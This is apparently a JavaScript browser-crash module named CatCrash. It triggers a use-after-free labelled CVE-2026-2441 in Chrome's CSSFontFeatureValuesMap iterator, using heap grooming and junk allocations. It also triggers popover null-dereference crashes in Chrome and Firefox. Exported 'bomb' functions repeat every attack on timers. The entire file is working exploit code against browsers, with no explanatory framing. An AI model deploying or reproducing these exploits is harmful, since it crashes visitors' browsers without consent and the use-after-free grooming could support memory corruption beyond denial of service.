(function () {
    'use strict';

    const CC = window.CatCrash = window.CatCrash || {};

    function put(map, key, value) {
        try {
            map.set(key, value);
            return;
        } catch (e) {}
        try {
            map.set(key, [value]);
            return;
        } catch (e) {}
        try {
            map.set(key, [value, value]);
        } catch (e) {}
    }

    function featureMap() {
        const style = document.createElement('style');
        document.head.appendChild(style);
        const name = 'CC' + Math.random().toString(36).slice(2);
        style.sheet.insertRule(
            '@font-feature-values ' + name + ' { @styleset { a: 1; b: 2; c: 3; d: 4; e: 5; f: 6; g: 7; h: 8; } }',
            0
        );
        const rule = style.sheet.cssRules[0];
        CC._fontStyles = CC._fontStyles || [];
        CC._fontStyles.push(style);
        return { rule: rule, map: rule.styleset };
    }

    function groom() {
        const style = document.createElement('style');
        document.head.appendChild(style);
        for (let i = 0; i < 50; i++) {
            try {
                style.sheet.insertRule(
                    '@font-feature-values Groom' + i + ' { @styleset { g' + i + ': ' + i + '; } }',
                    style.sheet.cssRules.length
                );
            } catch (e) {}
        }
        CC._groomStyle = style;
    }

    // CVE-2026-2441, CSSFontFeatureValuesMap iterator invalidation, chrome <= 144
    function uafPass() {
        try {
            const made = featureMap();
            const map = made.map;
            if (!map) return;

            const iterator = map.entries();
            let step = 0;
            while (step < 20) {
                const result = iterator.next();
                if (result.done) break;
                const key = result.value[0];
                try { map.delete(key); } catch (e) {}

                for (let i = 0; i < 512; i++) {
                    put(map, 's' + step + '_' + i, (i * 7 + step) & 0xffffffff);
                }

                if (step === 3 || step === 6) {
                    const junk = [];
                    for (let i = 0; i < 120000; i++) junk.push({ p: i });
                    CC._junk = junk;
                }
                step++;
            }
        } catch (e) {}
    }

    function uafForOf() {
        try {
            const made = featureMap();
            const map = made.map;
            if (!map) return;

            let n = 0;
            for (const entry of map) {
                const key = entry[0];
                try { map.delete(key); } catch (e) {}
                for (let i = 0; i < 512; i++) {
                    put(map, 'f' + n + '_' + i, i);
                }
                if (++n > 8) break;
            }
        } catch (e) {}
    }

    CC.fontUafBomb = function () {
        CC.try(groom);
        CC.try(uafPass);
        CC.try(uafForOf);

        CC.every(200, function () {
            CC.try(uafPass);
            CC.try(uafForOf);
        });
    };

    // showPopover null deref after the blur handler strips the popover attribute
    function popoverChrome() {
        try {
            const host = document.createElement('div');
            const btn = document.createElement('button');
            btn.textContent = 'x';
            const pop = document.createElement('div');
            pop.setAttribute('popover', '');
            const inp = document.createElement('input');
            inp.setAttribute('autofocus', '');
            pop.appendChild(inp);
            host.appendChild(btn);
            host.appendChild(pop);
            document.body.appendChild(host);

            btn.focus();
            btn.addEventListener('blur', function () {
                try { pop.removeAttribute('popover'); } catch (e) {}
            }, { once: true });

            try { pop.showPopover(); } catch (e) {}
            CC.later(120, function () { try { host.remove(); } catch (e) {} });
        } catch (e) {}
    }

    function popoverFirefox() {
        try {
            const pop = document.createElement('div');
            pop.setAttribute('popover', '');
            const inp = document.createElement('input');
            inp.setAttribute('autofocus', '');
            pop.appendChild(inp);
            document.body.appendChild(pop);

            inp.addEventListener('focus', function () {
                try { pop.removeAttribute('popover'); } catch (e) {}
            }, { once: true });

            try { pop.showPopover(); } catch (e) {}
            CC.later(120, function () { try { pop.remove(); } catch (e) {} });
        } catch (e) {}
    }

    CC.popoverBomb = function () {
        CC.every(300, function () {
            CC.try(popoverChrome);
            CC.try(popoverFirefox);
        });
    };
})();
